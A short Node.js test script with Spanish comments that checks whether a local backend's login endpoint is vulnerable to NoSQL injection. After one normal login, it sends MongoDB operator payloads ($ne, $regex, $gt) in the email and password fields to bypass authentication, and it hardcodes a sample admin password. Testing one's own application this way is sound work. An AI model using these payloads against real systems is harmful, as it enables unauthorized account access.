//Script de prueba de seguridad: intenta una inyección NoSQL en el login.
//Un atacante podría enviar operadores de MongoDB ($ne, $gt, $regex) en lugar de texto
//para que la consulta findOne encuentre un usuario sin conocer su contraseña.
//Uso (con el BackEnd en ejecución): node testAttack.js
const URL_LOGIN = process.env.URL_LOGIN || 'http://localhost:4000/api/login';

const testLogin = async (nombre, payload) => {
    try {
        const response = await fetch(URL_LOGIN, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify(payload)
        });
        const data = await response.json();
        console.log(`\n${nombre}`);
        console.log('Payload :', JSON.stringify(payload));
        console.log('Status  :', response.status);
        console.log('Respuesta:', JSON.stringify(data));
    } catch (error) {
        console.log(nombre, 'Error:', error.message);
    }
}; //Fin de testLogin

const main = async () => {
    //Prueba 1: login normal con datos correctos
    await testLogin('Prueba 1 - Login normal', { email: 'admin@constructora.com', password: 'Admin123*' });

    //Prueba 2: inyección con $ne (cualquier email y password que no sean nulos)
    await testLogin('Prueba 2 - Inyección $ne', { email: { $ne: null }, password: { $ne: null } });

    //Prueba 3: inyección con $regex en el email y $gt en el password
    await testLogin('Prueba 3 - Inyección $regex / $gt', { email: { $regex: '.*' }, password: { $gt: '' } });
}; //Fin de main

main();
